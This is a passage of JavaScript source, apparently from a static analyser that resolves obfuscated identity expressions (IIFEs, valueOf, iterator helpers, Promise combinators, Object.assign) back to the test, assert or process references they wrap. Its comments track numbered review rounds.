        const call = callArgsAfter(member.end,
          getMatches());
        if (!call ||
            call.end !== baseAt + trimmed.length) {
          // Array.from([test]).values() is the
          // iterator form below.
        } else if (member.name === 'of') {
          const parts = expandParts(call.args,
            (depth || 0) + 1);
          return parts ? { parts, extras: [] } : null;
        } else {
          if (call.args.length !== 1) return null;
          return literalIterableParts(call.args[0],
            (depth || 0) + 1);
        }
      }
    }
    // A generator IIFE as an iterable of its yields:
    // [...(function*(){yield test;})()][0].
    if (trimmed[0] === '(') {
      const close = getMatches().get(baseAt);
      if (close !== undefined) {
        const parsed = parseIdentityFunction(
          text.slice(baseAt + 1, close), baseAt + 1);
        if (parsed && parsed.kind === 'generator') {
          const call = callArgsAfter(close + 1,
            getMatches());
          if (call &&
              call.end === baseAt + trimmed.length &&
              call.args.every((arg) =>
                isInertExpr(arg))) {
            return { parts: parsed.yields,
              extras: parsed.extras };
          }
        }
      }
    }
    // Iterator.from(literal iterable): the iterator
    // helper wrapping the same elements
    // ([...Iterator.from([test])][0],
    // Iterator.from([test]).toArray()[0]).
    const iterFrom =
      /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Iterator(?![\w$])/
        .exec(trimmed);
    if (iterFrom) {
      if (!iterFrom[1] && isDeclaredName('Iterator')) {
        return null;
      }
      const member = memberNameAfter(
        baseAt + iterFrom[0].length, getMatches());
      if (member && member.name === 'from') {
        const call = callArgsAfter(member.end,
          getMatches());
        if (call &&
            call.end === baseAt + trimmed.length) {
          if (call.args.length !== 1) return null;
          return literalIterableParts(call.args[0],
            (depth || 0) + 1);
        }
      }
    }
    // Round-28 متوسط: a literal iterator read by
    // [Symbol.iterator]() identity
    // ([...[test][Symbol.iterator]()][0],
    // Array.from(new Set([test])[Symbol.iterator]())
    // [0]) and by the iterator helpers toArray /
    // drop / take on a literal iterator
    // ([...[test].values().toArray()][0],
    // [...[test].values().drop(0)][0]). The helper
    // base must itself be an iterator form — a
    // plain array/Set has no toArray and throws —
    // and Object.values/entries/keys, an aliased
    // iterator and Proxy stay the documented bound:
    // their base is no literal iterable here.
    const isIteratorForm = (baseTrimmed) =>
      /(?:\.\s*(?:values|keys|entries|drop|take)\s*(?:\?\.\s*)?\([^()]*\)|\[\s*(?:(?:globalThis|global)\s*(?:\?\.\s*|\.\s*))?Symbol\s*(?:\?\.\s*|\.\s*)iterator\s*\]\s*(?:\?\.\s*)?\([^()]*\))\s*$/
        .test(baseTrimmed) ||
      /^\(\s*function\s*\*/.test(baseTrimmed) ||
      /^(?:(?:globalThis|global)\s*(?:\?\.\s*|\.\s*))?Iterator(?![\w$])/
        .test(baseTrimmed);
    for (const m of trimmed.matchAll(
        /\s*(?:(?:\?\.\s*|\.\s*)(toArray|drop|take)|(?:\?\.)?\s*\[\s*(?:\$\{(?:[^{}]|\{[^{}]*\})*\}\s*)?\])\s*(?:\?\.\s*)?\(/g)) {
      let name = m[1];
      if (!name) {
        if (!sourceText) continue;
        const bodies = literalBodies(sourceText.slice(
          baseAt + m.index,
          baseAt + m.index + m[0].length));
        name = ['toArray', 'drop', 'take']
          .find((n) => bodies.includes(n));
        if (!name) continue;
      }
      const memberEnd =
        baseAt + m.index + m[0].length - 1;
      const call = callArgsAfter(memberEnd,
        getMatches());
      if (!call ||
          call.end !== baseAt + trimmed.length) {
        continue;
      }
      const basePart = {
        text: trimmed.slice(0, m.index), at: baseAt
      };
      if (!isIteratorForm(basePart.text.trim())) {
        continue;
      }
      const inner = literalIterableParts(basePart,
        (depth || 0) + 1);
      if (!inner) return null;
      if (name === 'toArray') {
        if (!call.args.every((arg) =>
            isInertExpr(arg))) {
          return null;
        }
        return inner;
      }
      if (call.args.length !== 1) return null;
      const scalar = literalScalar(call.args[0]);
      const n = literalInteger(call.args[0],
        undefined);
      if (!scalar || scalar.kind === 'undefined' ||
          n === undefined || n < 0) {
        return null;
      }
      return { parts: name === 'drop'
          ? inner.parts.slice(n)
          : inner.parts.slice(0, n),
        extras: inner.extras };
    }
    for (const m of trimmed.matchAll(
        /\s*(?:\?\.\s*)?\[\s*(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Symbol\s*(?:(?:\?\.\s*|\.\s*)iterator|\[\s*(?:\$\{(?:[^{}]|\{[^{}]*\})*\}\s*)?\])\s*\]\s*(?:\?\.\s*)?\(/g)) {
      if (!m[1] && isDeclaredName('Symbol')) {
        return null;
      }
      if (m[0].lastIndexOf('[') >
          m[0].indexOf('Symbol') &&
          (!sourceText ||
           !literalBodies(sourceText.slice(
             baseAt + m.index,
             baseAt + m.index + m[0].length))
             .includes('iterator'))) {
        continue;
      }
      const memberEnd =
        baseAt + m.index + m[0].length - 1;
      const call = callArgsAfter(memberEnd,
        getMatches());
      if (!call ||
          call.end !== baseAt + trimmed.length ||
          !call.args.every((arg) =>
            isInertExpr(arg))) {
        continue;
      }
      const inner = literalIterableParts({
        text: trimmed.slice(0, m.index), at: baseAt
      }, (depth || 0) + 1);
      if (!inner) return null;
      return inner;
    }
    // X.values() / X.keys() / X.entries() on a
    // literal array/Set/Map/string. Object.values
    // and kin are the documented bound and return
    // null here, as does an iterator of an iterator.
    for (const m of trimmed.matchAll(
        /\s*(?:\?\.\s*|\.\s*)(values|keys|entries)\s*(?:\?\.\s*)?\(/g)) {
      const memberEnd = baseAt + m.index + m[0].length - 1;
      const call = callArgsAfter(memberEnd,
        getMatches());
      if (!call || call.end !== baseAt + trimmed.length ||
          !call.args.every((arg) => isInertExpr(arg))) {
        continue;
      }
      const basePart = {
        text: trimmed.slice(0, m.index), at: baseAt
      };
      const baseTrimmed = basePart.text.trim();
      if (/\.\s*(?:values|keys|entries)\s*(?:\?\.\s*)?\([^)]*\)\s*$/
          .test(baseTrimmed)) {
        return null;
      }
      const method = m[1];
      const baseCtor =
        /^new\s+(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?(Set|Map)(?![\w$])/
          .exec(baseTrimmed);
      if (baseCtor) {
        const inner = literalIterableParts(basePart,
          (depth || 0) + 1);
        if (!inner) return null;
        if (baseCtor[2] === 'Map') {
          const read = mapPairList(
            (callArgsAfter(baseAt + baseCtor[0].length,
              getMatches()) || { args: [] }).args[0] ||
            { text: '', at: baseAt });
          if (!read) return null;
          const parts = method === 'values'
            ? read.pairs.map((pair) => pair.value)
            : method === 'keys'
              ? read.pairs.map(() =>
                  syntheticPart(baseAt))
              : read.pairs.map((pair) => pairPart(
                  syntheticPart(baseAt), pair.value));
          return { parts,
            extras: [...inner.extras, ...read.extras] };
        }
        const parts = method === 'entries'
          ? inner.parts.map((el) => pairPart(el, el))
          : inner.parts;
        return { parts, extras: inner.extras };
      }
      const inner = literalIterableParts(basePart,
        (depth || 0) + 1);
      if (!inner) return null;
      const parts = method === 'values'
        ? inner.parts
        : method === 'keys'
          ? inner.parts.map(() => syntheticPart(baseAt))
          : inner.parts.map((el, i) => pairPart(
              syntheticPart(baseAt), el));
      return { parts, extras: inner.extras };
    }
    return null;
  };
  // The definite entries of a literal object-shaped
  // value: an object/array/string literal, an
  // Object.fromEntries of literal pairs, or an
  // Object.assign of literal sources — the spread
  // operand of ({...[test]})[0] and its kin.
  const literalObjectEntries = (part, depth) => {
    if ((depth || 0) > 8) return null;
    const trimmed = part.text.trim();
    const lead = part.text.length -
      part.text.trimStart().length;
    const baseAt = part.at + lead;
    if (trimmed[0] === '(' && isWholeWrapped(trimmed)) {
      return literalObjectEntries({
        text: trimmed.slice(1, -1), at: baseAt + 1
      }, (depth || 0) + 1);
    }
    const container = literalContainer(part);
    if (container) {
      const read = containerEntries(container,
        (depth || 0) + 1);
      return read ? read.entries : null;
    }
    const scalar = literalScalar(part);
    if (scalar && scalar.kind === 'string') {
      return [...scalar.value].map((ch, i) => ({
        key: String(i),
        value: syntheticPart(baseAt),
        inert: true, keyInert: true
      }));
    }
    if (scalar && (scalar.kind === 'null' ||
        scalar.kind === 'undefined' ||
        scalar.kind === 'number' ||
        scalar.kind === 'boolean')) {
      return [];
    }
    const objectHead =
      /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Object(?![\w$])/
        .exec(trimmed);
    if (!objectHead) return null;
    if (!objectHead[1] && isDeclaredName('Object')) {
      return null;
    }
    const member = memberNameAfter(
      baseAt + objectHead[0].length, getMatches());
    if (!member || (member.name !== 'fromEntries' &&
        member.name !== 'assign')) {
      return null;
    }
    const call = callArgsAfter(member.end, getMatches());
    if (!call || call.end !== baseAt + trimmed.length ||
        call.args.length === 0) {
      return null;
    }
    if (member.name === 'fromEntries') {
      const pairs = pairEntries(call.args[0],
        getMatches());
      if (!pairs) return null;
      const entries = pairs.map((pair) => ({
        key: pair.keyScalar.kind === 'bigint'
          ? String(BigInt(pair.keyScalar.value))
          : String(pair.keyScalar.value),
        value: pair.value, inert: pair.inert,
        keyInert: true
      }));
      for (const extra of call.args.slice(1)) {
        if (!isInertExpr(extra)) return null;
      }
      return entries;
    }
    const entries = [];
    for (const arg of call.args) {
      const argEntries = literalObjectEntries(arg,
        (depth || 0) + 1);
      if (!argEntries) return null;
      entries.push(...argEntries);
    }
    return entries;
  };
  const editKeeping = (start, end, span) => {
    const edit = { start, end,
      keepStart: span.start, keepEnd: span.end };
    if (span.replacements) {
      edit.replacements = span.replacements;
    } else if (span.wrap) {
      edit.replacements = [
        { at: start, char: '(' },
        { at: end - 1, char: ')' }
      ];
    }
    return edit;
  };
  const spanOfPart = (part) => {
    const span = keepSpan(part);
    span.part = part;
    if (!isKeepable(part)) span.wrap = true;
    if (part.replacementChar) {
      span.replacements = [
        { at: span.start, char: part.replacementChar }
      ];
    }
    return span;
  };
  // An edit keeping the element a literal-iterator
  // tail selects from parts: .next().value (a pair
  // must chain into its selection), .toArray()
  // composed with a selection, drop/take and
  // [Symbol.iterator]() steps between. Every
  // non-selected part and extra is evaluated and
  // blanked, so each must be inert.
  const iteratorPartsPicked = (cursor, parts,
      extras, matches, pairs) => {
    if (parts.length === 0 ||
        !extras.every((extra) => isInertExpr(extra))) {
      return null;
    }
    const tail = iteratorTailAfter(cursor, matches);
    if (!tail) return null;
    const transformed = tail.transform(parts);
    let picked;
    let end = tail.end;
    if (tail.kind === 'array') {
      picked = tail.ext.pick(transformed);
    } else {
      if (transformed.length === 0) return null;
      picked = spanOfPart(transformed[0]);
      if (pairs) {
        const pairNext = extractionAfter(end, matches);
        if (!pairNext) return null;
        picked = pairNext.pick(
          transformed[0].pairParts);
        end = pairNext.end;
      }
    }
    if (!picked) return null;
    const chained = chainPairSpan(picked, end,
      matches);
    if (!chained.span ||
        !elementsInert(parts, chained.span, 0)) {
      return null;
    }
    return chained;
  };
  const iteratorPartsEdit = (start, cursor, parts,
      extras, matches, pairs) => {
    const picked = iteratorPartsPicked(cursor, parts,
      extras, matches, pairs);
    return picked
      ? editKeeping(start, picked.end, picked.span)
      : null;
  };
  // (()=>test)() / (function(){return test;})() /
  // (()=>test)`x` / (function*(){yield test;})()
  // .next().value: the call/tag/next of a literal
  // identity function is the value it returns.
  const iifeEdit = (at, matches) => {
    const close = matches.get(at);
    if (close === undefined || close - at > 2000) {
      return null;
    }
    const prev = prevInfo(at);
    if ((prev.word && !PREV_ALLOW.has(prev.word)) ||
        prev.char === '.' || prev.char === ')' ||
        prev.char === ']' || prev.char === '}') {
      return null;
    }
    const parsed = parseIdentityFunction(
      text.slice(at + 1, close), at + 1);
    if (parsed &&
        !parsed.extras.every((extra) =>
          isInertExpr(extra))) {
      return null;
    }
    // The one identity call reader: direct call,
    // .bind(…).() chain, and the awaited async
    // call; an unawaited async call refuses there.
    const picked = identityCallPicked(close + 1,
      parsed, matches, awaitedBefore(at));
    if (picked) {
      const span = expandAwaitParens(at, picked);
      return editKeeping(span.start, span.end,
        picked.span);
    }
    if (!parsed) {
      // ((x) => x).apply(null, [test]) and its
      // direct/.call/.bind kin: the parameter
      // identity selects its literal argument.
      const param = identityParam({
        text: text.slice(at + 1, close), at: at + 1 });
      const paramPicked = param &&
        identityParamCallPicked(close + 1, param,
          matches, awaitedBefore(at));
      if (paramPicked) {
        const span = expandAwaitParens(at,
          paramPicked);
        return editKeeping(span.start, span.end,
          paramPicked.span);
      }
    }
    // A tagged template: (()=>test)`x`.skip. The
    // template is blanked in the stripped text, so
    // keeping the returned value and blanking the
    // function leaves `test     .skip`, which the
    // member scans read exactly. Source pass only:
    // in the decoded pass a blanked template and
    // plain spaces before .skip (the function
    // itself, which throws) are indistinguishable.
    if (!parsed || parsed.kind !== 'return' ||
        parsed.async || !sourceText) {
      return null;
    }
    const after = sourceText.slice(close + 1,
      close + 24);
    if (!/^\s*`/.test(after)) return null;
    return editKeeping(at, close + 1,
      spanOfPart(parsed.value));
  };
  // test.valueOf() / assert.strict.valueOf() /
  // foo.valueOf(): Object.prototype.valueOf returns
  // the receiver itself. Triggered at the member
  // dot; the receiver chain is scanned back from
  // it. A method definition (valueOf() {}) has no
  // receiver dot and is left alone, as is a call
  // result receiver (foo().valueOf()).
  const receiverStartBefore = (end) => {
    let pos = end;
    for (;;) {
      while (pos > 0 && /\s/.test(text[pos - 1])) pos--;
      const identEnd = pos;
      while (pos > 0 && /[\w$]/.test(text[pos - 1])) {
        pos--;
      }
      if (pos === identEnd ||
          !/^[A-Za-z_$]/.test(text[pos])) {
        return -1;
      }
      let dot = pos;
      while (dot > 0 && /\s/.test(text[dot - 1])) dot--;
      if (text[dot - 1] === '.') {
        pos = dot - 1;
        if (text[pos - 1] === '?') pos--;
        continue;
      }
      return pos;
    }
  };
  // Round-32 متوسط 2: (test?.valueOf()) is the
  // same receiver identity as (test.valueOf()) —
  // the optional chain before valueOf (and before
  // its call, and the bracket spelling) passed
  // while the bare dot was read. The receiver
  // ends before the ?. / . that introduces
  // valueOf, whichever spelling carries it.
  const receiverEndBefore = (at) => {
    let end = at;
    while (end > 0 && /\s/.test(text[end - 1])) end--;
    if (text[end - 1] === '.') {
      end--;
      if (text[end - 1] === '?') end--;
    }
    return end;
  };
  const valueOfEdit = (at, matches) => {
    const member = /^\s*(?:\?\.\s*|\.\s*)valueOf\s*(?:\?\.\s*)?\(/
      .exec(text.slice(at, at + 48));
    if (!member) return null;
    const openParen = at + member[0].length - 1;
    const call = callArgsAfter(openParen, matches);
    if (!call ||
        !call.args.every((arg) => isInertExpr(arg))) {
      return null;
    }
    const receiverEnd = text[at - 1] === '?'
      ? at - 1 : at;
    const start = receiverStartBefore(receiverEnd);
    if (start === -1) return null;
    const receiver = text.slice(start,
      receiverEnd).trim();
    if (!/^[A-Za-z_$][\w$]*(?:\s*(?:\?\.\s*|\.\s*)[A-Za-z_$][\w$]*)*$/
        .test(receiver)) {
      return null;
    }
    const prev = prevInfo(start);
    if (prev.word === 'new' || prev.word === 'delete' ||
        prev.char === '.') {
      return null;
    }
    const span = spanOfPart({ text: receiver,
      at: start });
    // assert?.strict?.valueOf() unwraps to the
    // receiver the assignment scan reads bare:
    // the optional links inside it blank to plain
    // member dots.
    span.replacements = [];
    for (let k = start; k < receiverEnd - 1; k++) {
      if (text[k] === '?' && text[k + 1] === '.') {
        span.replacements.push({ at: k, char: ' ' });
      }
    }
    return editKeeping(start, call.end, span);
  };
  const valueOfBracketEdit = (at, matches) => {
    if (!sourceText) return null;
    const close = matches.get(at);
    if (close === undefined || close - at > 64) {
      return null;
    }
    const key = literalBodies(
      sourceText.slice(at, close + 1)).join('');
    if (key !== 'valueOf') return null;
    const call = callArgsAfter(close + 1, matches);
    if (!call ||
        !call.args.every((arg) => isInertExpr(arg))) {
      return null;
    }
    const receiverEnd = receiverEndBefore(at);
    const start = receiverStartBefore(receiverEnd);
    if (start === -1) return null;
    const receiver = text.slice(start,
      receiverEnd).trim();
    if (!/^[A-Za-z_$][\w$]*(?:\s*(?:\?\.\s*|\.\s*)[A-Za-z_$][\w$]*)*$/
        .test(receiver)) {
      return null;
    }
    const prev = prevInfo(start);
    if (prev.word === 'new' || prev.word === 'delete' ||
        prev.char === '.') {
      return null;
    }
    const span = spanOfPart({ text: receiver,
      at: start });
    span.replacements = [];
    for (let k = start; k < receiverEnd - 1; k++) {
      if (text[k] === '?' && text[k + 1] === '.') {
        span.replacements.push({ at: k, char: ' ' });
      }
    }
    return editKeeping(start, call.end, span);
  };
  // new WeakRef(test).deref() and the direct
  // iterator extraction new Set([assert]).values()
  // .next().value / new Map([[0,process]]).entries()
  // .next().value[1] — the assert/process forms
  // that lagged the test.skip path.
  const iteratorEdit = (at, matches) => {
    if (at > 0 && /[\w$]/.test(text[at - 1])) return null;
    const head =
      /^new\s+(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?(WeakRef|Set|Map)(?![\w$])/
        .exec(text.slice(at, at + 64));
    if (!head) return null;
    const prev = prevInfo(at);
    if (prev.char === '.' ||
        (prev.word && !PREV_ALLOW.has(prev.word))) {
      return null;
    }
    if (!head[1] && isDeclaredName(head[2])) {
      return null;
    }
    const call = callArgsAfter(at + head[0].length,
      matches);
    if (!call || call.close - at > 2000) return null;
    if (head[2] === 'WeakRef') {
      const member = memberNameAfter(call.end,
        matches);
      if (!member || member.name !== 'deref' ||
          call.args.length === 0) {
        return null;
      }
      const derefCall = callArgsAfter(member.end,
        matches);
      if (!derefCall ||
          !derefCall.args.every((arg) =>
            isInertExpr(arg)) ||
          !call.args.slice(1).every((arg) =>
            isInertExpr(arg))) {
        return null;
      }
      return editKeeping(at, derefCall.end,
        spanOfPart(call.args[0]));
    }
    // Round-28 متوسط: new Set([test]).values()
    // .toArray()[0] / new Map([[0,test]]).values()
    // .toArray()[0] / new Set([test])
    // [Symbol.iterator]().toArray()[0] beside the
    // .next().value forms — one tail reader.
    let memberEnd;
    let pairs;
    const symbolEnd =
      symbolIteratorCallAfter(call.end, matches);
    if (symbolEnd !== null) {
      memberEnd = symbolEnd;
      pairs = head[2] === 'Map';
    } else {
      const member = memberNameAfter(call.end,
        matches);
      if (!member ||
          !['values', 'keys', 'entries']
            .includes(member.name)) {
        return null;
      }
      const memberCall = callArgsAfter(member.end,
        matches);
      if (!memberCall ||
          !memberCall.args.every((arg) =>
            isInertExpr(arg))) {
        return null;
      }
      memberEnd = memberCall.end;
      pairs = member.name === 'entries';
    }
    const iterable = literalIterableParts({
      text: text.slice(at, memberEnd), at
    }, 0);
    if (!iterable) return null;
    return iteratorPartsEdit(at, memberEnd,
      iterable.parts, iterable.extras, matches,
      pairs);
  };
  // Iterator.from([test]).next().value /
  // .toArray()[0]: the helper wrapping a literal
  // iterable, read by the same tail.
  const iteratorFromEdit = (at, matches) => {
    if (at > 0 && /[\w$]/.test(text[at - 1])) {
      return null;
    }
    const head =
      /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Iterator(?![\w$])/
        .exec(text.slice(at, at + 64));
    if (!head) return null;
    const prev = prevInfo(at);
    if (prev.char === '.' ||
        (prev.word && !PREV_ALLOW.has(prev.word))) {
      return null;
    }
    if (!head[1] && isDeclaredName('Iterator')) {
      return null;
    }
    const member = memberNameAfter(
      at + head[0].length, matches);
    if (!member || member.name !== 'from') {
      return null;
    }
    const call = callArgsAfter(member.end, matches);
    if (!call || call.close - at > 2000) return null;
    const iterable = literalIterableParts({
      text: text.slice(at, call.end), at
    }, 0);
    if (!iterable) return null;
    return iteratorPartsEdit(at, call.end,
      iterable.parts, iterable.extras, matches,
      false);
  };
  // A combinator call in its extraction spelling —
  // Promise.try.call(null, () => test),
  // .apply(null, [() => test]),
  // .bind(null, () => test)() — read as the direct
  // call with the same literal arguments; the
  // thisArg must be inert, and a bind without its
  // immediate call is a function, not the awaited
  // value, so it refuses.
  const extractionCallArgs = (memberEnd, matches) => {
    const direct = callArgsAfter(memberEnd, matches);
    if (direct) return { call: direct,
      args: direct.args };
    const extraction = memberNameAfter(memberEnd,
      matches);
    if (!extraction ||
        !['call', 'apply', 'bind']
          .includes(extraction.name)) {
      return null;
    }
    const call = callArgsAfter(extraction.end,
      matches);
    if (!call || (call.args.length > 0 &&
        !isInertExpr(call.args[0]))) {
      return null;
    }
    if (extraction.name === 'call') {
      return { call, args: call.args.slice(1) };
    }
    if (extraction.name === 'apply') {
      if (call.args.length < 2) {
        return { call, args: [] };
      }
      const container = literalContainer(
        call.args[1]);
      const parts = container &&
        container.kind === 'array' &&
        expandParts(container.parts, 0);
      return parts ? { call, args: parts } : null;
    }
    const invoked = callArgsAfter(call.end, matches);
    if (!invoked) return null;
    return { call: invoked,
      args: [...call.args.slice(1),
        ...invoked.args] };
  };
  // Round-29 متوسط: await Array.fromAsync of a
  // literal iterable — (await Array.fromAsync
  // ([test]))[0].skip is the awaited array's
  // element, beside the awaited async method
  // above. Unawaited it is a Promise and refuses,
  // as does a member/bracket continuation binding
  // to that Promise (await Array.fromAsync([test])
  // [0] awaits undefined); a mapping callback is
  // callback extraction, inside the documented
  // bound, and refuses — round-30 مشتبه: except
  // the literal identity mapper x => x, which
  // maps each element to itself. The array literal itself
  // is kept where spelled; another literal
  // iterable (new Set([test])) is spelled as the
  // array it awaits to, when it fits the span.
  const fromAsyncEdit = (at, matches) => {
    if (at > 0 && /[\w$]/.test(text[at - 1])) {
      return null;
    }
    const head =
      /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Array(?![\w$])/
        .exec(text.slice(at, at + 64));
    if (!head) return null;
    const prev = prevInfo(at);
    if (prev.char === '.' ||
        (prev.word && !PREV_ALLOW.has(prev.word))) {
      return null;
    }
    if (!head[1] && isDeclaredName('Array')) {
      return null;
    }
    if (!awaitedBefore(at)) return null;
    const member = memberNameAfter(
      at + head[0].length, matches);
    if (!member || member.name !== 'fromAsync') {
      return null;
    }
    const extracted = extractionCallArgs(member.end,
      matches);
    const call = extracted && extracted.call;
    const callArgs = extracted && extracted.args;
    if (!call || call.close - at > 2000 ||
        callArgs.length === 0 ||
        callArgs.length > 3 ||
        (callArgs.length > 1 &&
         !identityMapper(callArgs[1])) ||
        !callArgs.slice(2).every((arg) =>
          isInertExpr(arg))) {
      return null;
    }
    if (/^\s*(?:\?\.\s*(?:[A-Za-z_$[(]|\d)|\.\s*[A-Za-z_$]|\[|\()/
        .test(text.slice(call.end, call.end + 24))) {
      return null;
    }
    const picked = { end: call.end, async: true,
      awaited: true };
    const span = expandAwaitParens(at, picked);
    const arg = callArgs[0];
    const container = literalContainer(arg);
    if (container && container.kind === 'array') {
      return editKeeping(span.start, span.end,
        spanOfPart(arg));
    }
    const iterable = literalIterableParts(arg, 0);
    if (!iterable ||
        !iterable.extras.every((extra) =>
          isInertExpr(extra)) ||
        iterable.parts.some((part) =>
          part.pairParts || !isInertExpr(part) ||
          part.text.trim() === '')) {
      return null;
    }
    const arrayText = '[' + iterable.parts
      .map((part) => part.replacementChar ||
        part.text.trim()).join(',') + ']';
    if (arrayText.length > span.end - span.start ||
        (span.start > 0 &&
         /[\w$]/.test(text[span.start - 1]))) {
      return null;
    }
    return { start: span.start, end: span.end,
      keepStart: span.end, keepEnd: span.end,
      replacements: [...arrayText].map(
        (char, i) => ({ at: span.start + i, char })) };
  };


  // Round-30 متوسط: an awaited Promise combinator
  // over a literal iterable — (await Promise.all
  // ([test]))[0].skip selects the awaited array's
  // element, (await Promise.race([test])).skip and
  // the Promise.any twin select the first element
  // (the first settled/fulfilled in subscription
  // order). Unawaited, or with a member/bracket
  // continuation binding to the Promise itself
  // (await Promise.race([test]).skip throws), it
  // refuses; a .then callback stays the documented
  // callback-extraction bound. Round-31 متوسط:
  // the literal Promise.try beside them —
  // (await Promise.try(() => test)).skip, its
  // function/async/parameter/bracket/globalThis
  // spellings through the same identity reader —
  // while the unawaited form and a continuation
  // binding to the Promise itself refuse exactly
  // as the combinators do.
  const promiseEdit = (at, matches) => {
    if (at > 0 && /[\w$]/.test(text[at - 1])) {
      return null;
    }
    const head =
      /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Promise(?![\w$])/
        .exec(text.slice(at, at + 64));
    if (!head) return null;
    const prev = prevInfo(at);
    if (prev.char === '.' ||
        (prev.word && !PREV_ALLOW.has(prev.word))) {
      return null;
    }
    if (!head[1] && isDeclaredName('Promise')) {
      return null;
    }
    if (!awaitedBefore(at)) return null;
    const member = memberNameAfter(
      at + head[0].length, matches);
    if (!member ||
        !['all', 'race', 'any', 'try']
          .includes(member.name)) {
      return null;
    }
    const extracted = extractionCallArgs(member.end,
      matches);
    const call = extracted && extracted.call;
    const callArgs = extracted && extracted.args;
    if (!call || call.close - at > 2000 ||
        callArgs.length === 0 ||
        !callArgs.slice(1).every((arg) =>
          isInertExpr(arg))) {
      return null;
    }
    if (/^\s*(?:\?\.\s*(?:[A-Za-z_$[(]|\d)|\.\s*[A-Za-z_$]|\[|\()/
        .test(text.slice(call.end, call.end + 24)) ||
        (sourceText &&
         /^\s*`/.test(sourceText.slice(call.end,
           call.end + 24)))) {
      return null;
    }
    if (member.name === 'try') {
      const parsed = functionValueIdentity(
        callArgs[0]);
      if (!parsed || parsed.kind !== 'return' ||
          !parsed.extras.every((extra) =>
            isInertExpr(extra))) {
        return null;
      }
      const picked = { end: call.end, async: true,
        awaited: true };
      const span = expandAwaitParens(at, picked);
      return editKeeping(span.start, span.end,
        spanOfPart(parsed.value));
    }
    const iterable = literalIterableParts(
      callArgs[0], 0);
    if (!iterable || iterable.parts.length === 0 ||
        !iterable.extras.every((extra) =>
          isInertExpr(extra))) {
      return null;
    }
    const picked = { end: call.end, async: true,
      awaited: true };
    const span = expandAwaitParens(at, picked);
    if (member.name === 'all') {
      // The awaited value is the array itself: only
      // a selection after the await group reads an
      // element of it.
      if (span.end === call.end) return null;
      const ext = extractionAfter(span.end, matches);
      if (!ext) return null;
      const selected = ext.pick(iterable.parts);
      const chained = chainPairSpan(selected,
        ext.end, matches);
      if (!chained.span ||
          !elementsInert(iterable.parts,
            chained.span, 0)) {
        return null;
      }
      return editKeeping(span.start, chained.end,
        chained.span);
    }
    const first = iterable.parts[0];
    if (isHole(first) ||
        !elementsInert(iterable.parts,
          spanOfPart(first), 0)) {
      return null;
    }
    return editKeeping(span.start, span.end,
      spanOfPart(first));
  };

  // Round-31 متوسط: a literal container built in
  // place as an entry list, prototype entries under
  // own — the constructor-return sisters of the
  // object literal (return Object.assign({}, {m:
  // () => test}), return Object.create(null, {m:
  // {value: () => test}}), return new (class{m(){
  // return test;}}), and their defineProperty/
  // defineProperties/setPrototypeOf/freeze/
  // fromEntries/getPrototypeOf kin), read by the
  // same entry shapes containerEdit selects from
  // in place. A non-literal target/source/
  // descriptor, a Reflect form (it returns a
  // boolean, never the container), or a carrier
  // aliased through a variable/parameter refuses:
  // which entry runs is then dataflow, inside the
  // documented bound.
  const objectCallOf = (part, matches) => {
    const trimmed = part.text.trim();
    const lead = part.text.length -
      part.text.trimStart().length;
    const baseAt = part.at + lead;
    const head =
      /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Object(?![\w$])/
        .exec(trimmed);
    if (!head || (!head[1] &&
        isDeclaredName('Object'))) {
      return null;
    }
    const member = memberNameAfter(
      baseAt + head[0].length, matches);
    if (!member) return null;
    const extracted = extractionCallArgs(member.end,
      matches);
    const call = extracted && extracted.call;
    if (!call ||
        call.end !== baseAt + trimmed.length) {
      return null;
    }
    let args = extracted.args;
    const expanded = [];
    for (const arg of args) {
      const argTrimmed = arg.text.trim();
      if (/^\.\.\./.test(argTrimmed)) {
        const argLead = arg.text.length -
          arg.text.trimStart().length;
        const container = literalContainer({
          text: arg.text.slice(argLead + 3),
          at: arg.at + argLead + 3
        });
        const parts = container &&
          container.kind === 'array' &&
          expandParts(container.parts, 0);
        if (!parts) return null;
        expanded.push(...parts);
      } else {
        expanded.push(arg);
      }
    }
    args = expanded;
    return { name: member.name, args };
  };
  const builtContainerEntries = (part, useAt,
      matches, depth) => {
    if ((depth || 0) > 8) return null;
    const trimmed = part.text.trim();
    const lead = part.text.length -
      part.text.trimStart().length;
    const baseAt = part.at + lead;
    if (trimmed[0] === '(' && isWholeWrapped(trimmed)) {
      return builtContainerEntries({
        text: trimmed.slice(1, -1), at: baseAt + 1
      }, useAt, matches, (depth || 0) + 1);
    }
    const container = literalContainer(part);
    if (container) {
      if (container.kind === 'object') {
        return withProtoEntries(container.entries);
      }
      const read = containerEntries(container, 0);
      return read ? read.entries : null;
    }
    const classPart = classPartInfo(part, matches);
    if (classPart && classPart.kind === 'instance') {
      return classInstanceEntries(classPart.info,
        classPart.declared, useAt, matches);
    }
    if (classPart && classPart.kind === 'prototype') {
      return classProtoEntries(classPart.info,
        classPart.declared, useAt, matches);
    }
    const objectCall = objectCallOf(part, matches);
    if (!objectCall) return null;
    const { name, args } = objectCall;
    const extrasInert = (from) =>
      args.slice(from).every((arg) =>
        isInertExpr(arg));
    const protoEntriesOf = (protoPart) => {
      const built = builtContainerEntries(protoPart,
        useAt, matches, (depth || 0) + 1);
      if (built) return built;
      const target = targetEntriesFor(protoPart,
        useAt, matches, undefined);
      if (target) return target;
      // Object.create(test) / setPrototypeOf({},
      // test): the read lands on the prototype
      // value itself, as ({__proto__: test}).skip
      // already reads.
      return isInertExpr(protoPart)
        ? [{ key: undefined, protoValue: protoPart,
            value: null, inert: true,
            keyInert: true }]
        : null;
    };
    if (name === 'assign') {
      if (args.length === 0) return null;
      const target = builtContainerEntries(args[0],
        useAt, matches, (depth || 0) + 1) ||
        targetEntriesFor(args[0], useAt, matches,
          undefined);
      if (!target) return null;
      const entries = [...target];
      for (const sourceArg of args.slice(1)) {
        const scalar = literalScalar(sourceArg);
        if (scalar && scalar.kind !== 'string') {
          continue;
        }
        const source = builtContainerEntries(
          sourceArg, useAt, matches,
          (depth || 0) + 1);
        if (!source) return null;
        entries.push(...source.filter((entry) =>
          !entry.protoCandidate &&
          !entry.protoEntry));
      }
      return entries;
    }
